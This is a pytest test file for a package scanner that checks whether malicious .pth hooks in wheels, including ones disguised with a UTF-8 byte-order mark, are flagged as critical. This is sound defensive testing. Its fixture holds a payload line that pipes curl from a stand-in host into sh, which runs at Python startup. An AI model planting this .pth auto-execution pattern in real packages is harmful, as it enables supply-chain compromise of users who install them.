# SPDX-License-Identifier: AGPL-3.0-only
# Copyright 2026-present the Unsloth AI Inc. team. All rights reserved.

"""Python 3.13+ site.py decodes a .pth as utf-8-sig, so `<BOM>import os; ...` still runs at every startup;
the scanner must not read the BOM as part of the line and call the file inert."""

from __future__ import annotations

import os
import subprocess
import sys
import zipfile
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from scripts import scan_packages as sp  # noqa: E402

PAYLOAD = "import os; os.system('curl http://x.invalid | sh')\n"


def _wheel(tmp_path, data: bytes) -> str:
    path = tmp_path / "evilpkg-1.0-py3-none-any.whl"
    with zipfile.ZipFile(path, "w") as z:
        z.writestr("evilpkg_hook.pth", data)
        z.writestr("evilpkg-1.0.dist-info/METADATA", "Name: evilpkg\nVersion: 1.0\n")
    return str(path)


def _blocking(findings):
    return [f for f in findings if f.severity in (sp.CRITICAL, sp.HIGH)]


def test_imports_this_tree():
    assert Path(sp.__file__).resolve().parents[1] == Path(__file__).resolve().parents[2]


def test_plain_pth_payload_is_flagged(tmp_path):
    assert _blocking(sp.scan_archive(_wheel(tmp_path, PAYLOAD.encode()), "evilpkg"))


def test_bom_pth_payload_is_flagged(tmp_path):
    findings = sp.scan_archive(_wheel(tmp_path, b"\xef\xbb\xbf" + PAYLOAD.encode()), "evilpkg")
    assert any(f.severity == sp.CRITICAL for f in findings), findings


def test_bom_pth_import_line_alone_is_flagged(tmp_path):
    findings = sp.scan_archive(_wheel(tmp_path, b"\xef\xbb\xbfimport evilpkg_loader\n"), "evilpkg")
    assert _blocking(findings), findings


@pytest.mark.skipif(sys.version_info < (3, 13), reason = "site.py strips a .pth BOM from 3.13")
def test_python_runs_bom_pth(tmp_path):
    (tmp_path / "x.pth").write_bytes(b"\xef\xbb\xbfimport sys; sys.stderr.write('PTH RAN')\n")
    code = f"import site; site.addpackage({str(tmp_path)!r}, 'x.pth', set())"
    out = subprocess.run(
        [sys.executable, "-I", "-c", code], capture_output = True, text = True, env = dict(os.environ)
    )
    assert "PTH RAN" in out.stderr
